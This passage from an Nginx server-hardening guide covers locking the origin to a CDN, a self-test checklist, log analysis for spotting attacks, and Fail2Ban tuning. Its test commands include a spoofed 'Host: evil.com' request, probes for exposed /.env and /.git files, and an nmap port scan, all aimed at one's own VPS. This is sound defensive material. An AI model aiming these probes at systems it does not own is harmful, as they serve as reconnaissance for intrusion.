  - **Gotcha:** Note that if you enable `Fail2Ban` on a server behind Cloudflare, banning the restored visitor IP in local `ufw`/`iptables` **will not block them**, because the TCP packet still arrives from Cloudflare's edge IP! Behind a CDN, Fail2Ban must either call the CDN's API (e.g., Cloudflare Firewall/WAF API action) or you rely on Nginx `limit_req` + CDN WAF rules.

---

### 7.2 Preventing Direct-to-Origin CDN Bypass (Authenticated Origin Pulls & IP Allowlisting)
- **What it is:** Locking port `80`/`443` on your VPS so *only* your CDN/WAF can connect, plus cryptographic mTLS verification (`ssl_client_certificate` + `ssl_verify_client on`).
- **How it works internally:**
  1. **Network Layer (UFW / Cloud Firewall):** Remove public `ufw allow 80/tcp` and `443/tcp` rules, and instead allow `443/tcp` **only** from your CDN's published IP ranges.
  2. **TLS Layer (Authenticated Origin Pulls):** Even if an attacker is on a shared CDN edge IP or discovers your origin IP via historical DNS records (SecurityTrails, Shodan), Nginx demands a client TLS certificate signed by the CDN's Origin Pull CA (`ssl_verify_client on;`). Without it, the TLS handshake fails before any HTTP request is processed.
- **Why it is needed (Real-world attack scenario):** You put Cloudflare in front of your site to stop DDoS attacks. An attacker looks up your VPS's real IPv4 address from old DNS history or an email `SPF` record, then aims their DDoS / `sqlmap` directly at `https://203.0.113.10` with `Host: example.com`, completely bypassing Cloudflare's WAF and DDoS shield!
- **Production config:**
  ```nginx
  # Inside server { listen 443 ssl; ... } when using Cloudflare Authenticated Origin Pulls:
  ssl_client_certificate /etc/nginx/certs/cloudflare-origin-pull-ca.pem;
  ssl_verify_client on;
  ```
  *(Download the official CA certificate from your CDN provider's documentation and verify its SHA-256 checksum.)*

---

## Part 8: Auditing, Testing & Incident Response

Never assume a security configuration works until you actively test it and verify the headers, TLS handshake, rate limits, and open ports from the outside.

### 8.1 Step-by-Step Verification Checklist

#### 1. Validate Nginx Syntax & Dump Effective Config
```bash
# Check syntax and file permissions
sudo nginx -t

# Dump the FULL compiled configuration (invaluable for spotting include/inheritance bugs)
sudo nginx -T | less
```

#### 2. Verify HTTP Security Headers & `always` Behavior
```bash
# Test a 200 OK response
curl -sI https://example.com/ | grep -iE "strict-transport|content-security|x-frame|x-content-type|referrer|permissions|cross-origin|server"

# Test a 404 error response to confirm the 'always' flag is working!
curl -sI https://example.com/nonexistent-test-page | grep -iE "strict-transport|content-security|x-frame|x-content-type"

# Verify dotfiles and backups are blocked (expect 404 or 403, NEVER 200)
curl -s -o /dev/null -w "%{http_code}\n" https://example.com/.env
curl -s -o /dev/null -w "%{http_code}\n" https://example.com/.git/HEAD

# Verify Host header injection is dropped (expect empty reply / connection reset from 444)
curl -sI -H "Host: evil.com" https://YOUR_VPS_IP/
```

#### 3. Audit TLS 1.2/1.3, Ciphers & OCSP Stapling
```bash
# Verify TLS 1.3 handshake and OCSP stapling status
openssl s_client -connect example.com:443 -servername example.com -tls1_3 -status < /dev/null 2>/dev/null | grep -E "Protocol|Cipher|OCSP Response Status"

# Verify legacy TLS 1.0 / 1.1 are REJECTED (should fail handshake)
openssl s_client -connect example.com:443 -tls1 < /dev/null
openssl s_client -connect example.com:443 -tls1_1 < /dev/null
```

#### 4. Port Scan Your Own VPS (Verify Zero Exposed Backend Ports)
Run from an **external** machine (never from `localhost`, which bypasses UFW):
```bash
nmap -Pn -sT -p 1-10000 YOUR_VPS_IP
# Expected open ports ONLY: 22 (or custom SSH), 80, 443.
# Port 8080, 3000, 5432, 6379, 27017 MUST be filtered/closed!
```

#### 5. Test Rate Limiting (`ab` / `hey`)
```bash
# Send 30 rapid requests (concurrency 10) to /auth/login and count HTTP status codes
hey -n 30 -c 10 https://example.com/auth/login
# Look for Status code distribution: initial burst -> 200/401, excess -> 429 Too Many Requests!
```

---

### 8.2 Reading Nginx Logs for Live Attack Detection & Tuning

#### Checking `error.log` (Rate Limits, Buffer Overflows, Worker Exhaustion)
```bash
# Watch live Nginx errors
sudo tail -f /var/log/nginx/error.log
```
What to look for:
- `limiting requests, excess: 5.200 by zone "req_api", client: 198.51.100.42`:
  Shows `limit_req` actively blocking an IP. If you see legitimate users hitting this on normal page loads, increase `burst=` (with `nodelay` or `delay=`) rather than raising `rate=`.
- `limiting connections by zone "conn_per_ip"`:
  Shows `limit_conn` rejecting concurrent sockets.
- `worker_connections are not enough`:
  Urgent: either you're under a connection flood (check `ss -tan | awk '{print $1}' | sort | uniq -c`) or `worker_connections` needs to be raised alongside `worker_rlimit_nofile`.

#### Analyzing `access.log` (Top Attackers, Status Codes & Scanner Paths)
```bash
# Top 15 IP addresses hitting your server right now
awk '{print $1}' /var/log/nginx/access.log | sort | uniq -c | sort -rn | head -n 15

# Top IPs triggering 429 (rate limited) or 404 (scanning)
awk '$9 == 429 || $9 == 404 {print $1, $7, $9}' /var/log/nginx/access.log | sort | uniq -c | sort -rn | head -n 20

# HTTP status code breakdown across the current log
awk '{print $9}' /var/log/nginx/access.log | sort | uniq -c | sort -rn

# Top User-Agents (spot scrapers or attack tools)
awk -F'"' '{print $6}' /var/log/nginx/access.log | sort | uniq -c | sort -rn | head -n 15
```

#### Tuning Without Blocking Real Users
1. **Use `limit_req_dry_run on;` (Nginx 1.17.1+):** Enables rate-limit logging in `error.log` **without** actually returning `429` to users. Run this for 24–48 hours on new routes to measure real traffic bursts before enforcing.
2. **Separate static assets from API/Auth zones:** Never apply strict `limit_req` to `/assets/`, `/images/`, or `.js`/`.css` bundles—a single page load can fire 25+ static asset requests concurrently.
3. **Verify Fail2Ban bans:**
   ```bash
   sudo fail2ban-client status
   sudo fail2ban-client status nginx-rate-limit
   # Unban a falsely blocked IP immediately:
   sudo fail2ban-client set nginx-rate-limit unbanip 203.0.113.55
   ```
